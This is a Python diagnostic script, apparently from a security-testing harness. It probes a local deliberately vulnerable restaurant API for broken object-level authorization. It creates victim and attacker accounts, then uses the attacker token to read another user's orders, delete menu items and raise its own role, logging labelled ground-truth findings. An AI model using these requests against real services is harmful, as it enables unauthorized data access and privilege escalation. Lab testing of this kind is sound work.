"""Diagnostic: test BOLA trực tiếp trên DVR API đang chạy."""
import sys, traceback, random, requests, json

API = "http://127.0.0.1:8091"
seed = 1
rng = random.Random(seed)
suffix = rng.randint(10000, 99999)
uA = f"victim_{seed}_{suffix}"; pwA = "P@ssw0rd_A"
uB = f"attacker_{seed}_{suffix+1}"; pwB = "P@ssw0rd_B"
findings = []

try:
    print("1. Healthcheck...")
    r = requests.get(f"{API}/healthcheck", timeout=5)
    print(f"   -> {r.status_code} {r.text}")

    print(f"2. Register {uA}...")
    r = requests.post(f"{API}/register", json={"username": uA, "password": pwA, "phone_number": "0901234567"}, timeout=10)
    print(f"   -> {r.status_code} {r.text[:120]}")

    print(f"3. Register {uB}...")
    r = requests.post(f"{API}/register", json={"username": uB, "password": pwB, "phone_number": "0909876543"}, timeout=10)
    print(f"   -> {r.status_code} {r.text[:120]}")

    print("4. Login A...")
    r = requests.post(f"{API}/token", data={"username": uA, "password": pwA}, timeout=10)
    print(f"   -> {r.status_code}")
    tA = r.json().get("access_token") if r.status_code == 200 else None
    hdA = {"Authorization": f"Bearer {tA}"} if tA else {}

    print("5. Login B...")
    r = requests.post(f"{API}/token", data={"username": uB, "password": pwB}, timeout=10)
    print(f"   -> {r.status_code}")
    tB = r.json().get("access_token") if r.status_code == 200 else None
    hdB = {"Authorization": f"Bearer {tB}"} if tB else {}

    print("6. Create order (A)...")
    r = requests.post(f"{API}/orders", json={"items": [{"item_id": 1, "quantity": 1}]}, headers=hdA, timeout=10)
    print(f"   -> {r.status_code} {r.text[:200]}")
    oid = r.json().get("id") if r.status_code in (200, 201) else None
    print(f"   order_id: {oid}")

    if oid:
        print("7. BOLA: GET /orders/{oid} with B token...")
        r = requests.get(f"{API}/orders/{oid}", headers=hdB, timeout=10)
        print(f"   -> {r.status_code}")
        if r.status_code == 200:
            findings.append("GT-1: /orders/{id} BOLA")
            print("   [BOLA!] GT-1 confirmed")

        print("8. BOLA: GET /orders/status/{oid} with B token...")
        r = requests.get(f"{API}/orders/status/{oid}", headers=hdB, timeout=10)
        print(f"   -> {r.status_code}")
        if r.status_code == 200:
            findings.append("GT-2: /orders/status/{id} BOLA")
            print("   [BOLA!] GT-2 confirmed")

    print("9. BOLA: DELETE /menu/{id} with Customer token...")
    r = requests.get(f"{API}/menu", timeout=10)
    if r.status_code == 200 and r.json():
        item_id = r.json()[0].get("id", 1)
        r2 = requests.delete(f"{API}/menu/{item_id}", headers=hdB, timeout=10)
        print(f"   -> DELETE /menu/{item_id}: {r2.status_code}")
        if r2.status_code == 200:
            findings.append("GT-3: DELETE /menu/{id} vertical BOLA")
            print("   [BOLA!] GT-3 confirmed")
    else:
        print("   -> No menu items")

    print("10. BOLA: PUT /users/update_role with Customer token...")
    rme = requests.get(f"{API}/profile", headers=hdB, timeout=10)
    if rme.status_code == 200:
        my_un = rme.json().get("username")
        r = requests.put(f"{API}/users/update_role", headers=hdB, json={"username": my_un, "role": "Chef"}, timeout=10)
        print(f"   -> {r.status_code} {r.text[:100]}")
        if r.status_code == 200:
            findings.append("GT-5: /users/update_role escalation BOLA")
            print("   [BOLA!] GT-5 confirmed")

    print()
    print(f"=== RESULTS: {len(findings)} BOLA findings ===")
    for f in findings:
        print(f"  {f}")
    print("DONE")

except Exception as e:
    print(f"ERROR: {e}")
    traceback.print_exc()
